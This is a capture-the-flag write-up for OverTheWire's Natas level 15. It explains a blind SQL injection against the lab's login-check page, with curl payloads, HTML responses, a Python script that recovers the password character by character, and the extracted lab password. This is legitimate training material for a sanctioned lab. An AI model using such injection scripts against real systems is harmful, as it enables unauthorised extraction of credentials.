# How to solve
On this level we are limited to boolean output(if the query returned 1+ rows then true, else false) so well need to perform a *Blind SQL Injection*.
## Notes 
This was the level that felt the most real, in other words, that felt like a real attack that I needed to create scripts to BUILD the password. I could've used Burp Suite, but for now I think its better for my understanding to do everything by hand.
# Commands used
First we need to find the right column and a good guess is a username column with natas16 as a value:

``` shell
./scripts/post_curl_script.sh 15 GB6USCJYJjwLyYhZUNkE1NwDueiTow6g "username=\" OR substring(username,1,7) = 'natas16' -- &submit=Submit"
```

And the output was:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas15", "pass": "GB6USCJYJjwLyYhZUNkE1NwDueiTow6g" };</script></head>
<body>
<h1>natas15</h1>
<div id="content">
This user exists.<br><div id="viewsource"><a href="index-source.html">View sourcecode</a></div>
</div>
</body>
</html>
```

So not only the column exists but there is a row with natas16 as username
Now we need to find the password column that is what interest us

``` shell
./scripts/post_curl_script.sh 15 GB6USCJYJjwLyYhZUNkE1NwDueiTow6g "username=\" OR substring(password,1,1) = 'a' -- &submit=Submit"
```
And the output was:

``` html
<html>
<head>
<!-- This stuff in the header has nothing to do with the level -->
<link rel="stylesheet" type="text/css" href="http://natas.labs.overthewire.org/css/level.css">
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/jquery-ui.css" />
<link rel="stylesheet" href="http://natas.labs.overthewire.org/css/wechall.css" />
<script src="http://natas.labs.overthewire.org/js/jquery-1.9.1.js"></script>
<script src="http://natas.labs.overthewire.org/js/jquery-ui.js"></script>
<script src=http://natas.labs.overthewire.org/js/wechall-data.js></script><script src="http://natas.labs.overthewire.org/js/wechall.js"></script>
<script>var wechallinfo = { "level": "natas15", "pass": "GB6USCJYJjwLyYhZUNkE1NwDueiTow6g" };</script></head>
<body>
<h1>natas15</h1>
<div id="content">
This user doesn't exist.<br><div id="viewsource"><a href="index-source.html">View sourcecode</a></div>
</div>
</body>
</html>
```
So exists a column with the name password on the users table
So now we need to build the password, character by character, knowing that the previous passwords were all 32 characters long

``` python
import requests
import string
from requests.auth import HTTPBasicAuth

basicAuth=HTTPBasicAuth('natas15', 'GB6USCJYJjwLyYhZUNkE1NwDueiTow6g')
headers = {'Content-Type': 'application/x-www-form-urlencoded'}

u="http://natas15.natas.labs.overthewire.org/index.php?debug"

password="" # start with blank password
count = 1   # substr() length argument starts at 1
PASSWORD_LENGTH = 32  # previous passwords were 32 chars long
VALID_CHARS = string.digits + string.ascii_letters

while count <= PASSWORD_LENGTH:
    for c in VALID_CHARS:
        payload="username=natas16" + \
                "\" AND " + \
                "BINARY substring(password,1," + str(count) + ")" + \
                " = '" + password + c + "'" + \
                " -- "


        response = requests.post(u, data=payload, headers=headers, auth=basicAuth, verify=False)

        if 'This user exists.' in response.text:
            print("Found one more char : %s" % (password+c))
            password += c
            count = count + 1
            break

print("Done!")
```
And the output was:

``` txt
Found one more char : X
Found one more char : Xm
Found one more char : Xm6
Found one more char : Xm6X
Found one more char : Xm6XE
Found one more char : Xm6XEe
Found one more char : Xm6XEeR
Found one more char : Xm6XEeRN
Found one more char : Xm6XEeRN3
Found one more char : Xm6XEeRN3z
Found one more char : Xm6XEeRN3zs
Found one more char : Xm6XEeRN3zsG
Found one more char : Xm6XEeRN3zsGj
Found one more char : Xm6XEeRN3zsGjR
Found one more char : Xm6XEeRN3zsGjRD
Found one more char : Xm6XEeRN3zsGjRDq
Found one more char : Xm6XEeRN3zsGjRDqB
Found one more char : Xm6XEeRN3zsGjRDqBP
Found one more char : Xm6XEeRN3zsGjRDqBPm
Found one more char : Xm6XEeRN3zsGjRDqBPmu
Found one more char : Xm6XEeRN3zsGjRDqBPmuq
Found one more char : Xm6XEeRN3zsGjRDqBPmuqA
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAV
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAVV
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAVV6
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAVV65
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAVV65k
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAVV65k7
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAVV65k7e
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAVV65k7e3
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAVV65k7e3G
Found one more char : Xm6XEeRN3zsGjRDqBPmuqAVV65k7e3Gb
Done!
```
# Password for the next level
Xm6XEeRN3zsGjRDqBPmuqAVV65k7e3Gb
